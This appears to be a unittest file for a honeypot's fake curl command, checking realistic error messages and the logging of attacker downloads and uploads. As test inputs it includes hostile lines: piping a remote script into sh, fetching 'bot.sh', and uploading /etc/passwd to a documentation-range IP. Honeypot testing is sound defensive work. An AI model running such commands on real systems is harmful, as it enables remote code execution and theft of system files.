"""curl emulation: real curl 7.81.0 messages and VFS side effects."""

import os
import sys
import unittest

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(ROOT, "Honeypot"))

import state_manager as sm  # noqa: E402

TRY_HELP = "curl: try 'curl --help' or 'curl --manual' for more information"


class Curl(unittest.TestCase):
    def setUp(self):
        sm._log_unknown_command = lambda *a, **k: None
        self.requests = []
        sm._log_net_request = lambda ev, ip, port: self.requests.append(ev)
        self.vfs = sm.create_session_vfs()

    def run_cmd(self, cmd):
        return sm.get_response(cmd, username="ubuntu", client_ip="10.0.0.5", client_port=1, vfs=self.vfs)

    def test_usage_errors(self):
        self.assertEqual(self.run_cmd("curl"), TRY_HELP)
        self.assertEqual(self.run_cmd("curl -O"), "curl: no URL specified!\n" + TRY_HELP)
        self.assertEqual(self.run_cmd("curl -X"), "curl: option -X: requires parameter\n" + TRY_HELP)
        self.assertEqual(self.run_cmd("curl --fake-option"), "curl: option --fake-option: is unknown\n" + TRY_HELP)
        self.assertEqual(self.run_cmd("curl http://"), "curl: (3) URL using bad/illegal format or missing URL")

    def test_local_ports_match_persona(self):
        self.assertEqual(
            self.run_cmd("curl http://localhost:8080/"),
            "curl: (7) Failed to connect to localhost port 8080 after 0 ms: Connection refused",
        )
        self.assertEqual(self.run_cmd("curl -s http://localhost:9200/"), "")

    def test_public_ip_lookup_uses_persona_ip(self):
        self.assertEqual(self.run_cmd("curl api.ipify.org"), sm._PERSONA_PUBLIC_IP)

    def test_unresolvable_and_unrouted(self):
        self.assertEqual(self.run_cmd("curl http://nas/"), "curl: (6) Could not resolve host: nas")
        self.assertTrue(self.run_cmd("curl http://10.0.0.7/").endswith(sm._HANG_SENTINEL))

    def test_download_creates_file_and_is_reported(self):
        out = self.run_cmd("curl -O http://203.0.113.9/bot.sh")
        self.assertIn("% Total", out)
        self.assertIn("bot.sh", self.run_cmd("ls"))
        self.assertEqual(self.requests[-1]["url"], "http://203.0.113.9/bot.sh")

    def test_silent_pipe_to_shell_prints_nothing(self):
        self.assertEqual(self.run_cmd("curl -fsSL http://203.0.113.9/x.sh | sh"), "")
        self.assertEqual(self.requests[-1]["host"], "203.0.113.9")

    def test_remote_name_without_file(self):
        self.assertEqual(
            self.run_cmd("curl -O http://example.com"),
            "curl: Remote file name has no length!\n"
            "curl: (23) Failed writing received data to disk/application",
        )

    def test_upload_of_missing_file(self):
        self.assertEqual(
            self.run_cmd("curl -F 'file=@nope' http://203.0.113.9/up"),
            "curl: (26) Failed to open/read local data from file/application",
        )

    def test_upload_records_exfiltrated_path(self):
        self.run_cmd("curl -F 'file=@/etc/passwd' http://203.0.113.9/upload")
        self.assertEqual(self.requests[-1]["uploads"], ["/etc/passwd"])
        self.assertEqual(self.requests[-1]["method"], "POST")

    def test_warnings(self):
        self.assertTrue(self.run_cmd("curl -X HEAD http://example.com").startswith(
            "Warning: Setting custom HTTP method to HEAD with -X/--request may not work the \n"))
        self.assertEqual(self.run_cmd("curl -s -X HEAD http://example.com"), "")

    def test_file_scheme_reads_vfs(self):
        self.assertEqual(self.run_cmd("curl file:///etc/hostname"), "ip-172-31-37-204")

    def test_static_table_still_wins(self):
        self.assertEqual(self.run_cmd("curl -s ipinfo.io"), sm._IPINFO_JSON)


if __name__ == "__main__":
    unittest.main()
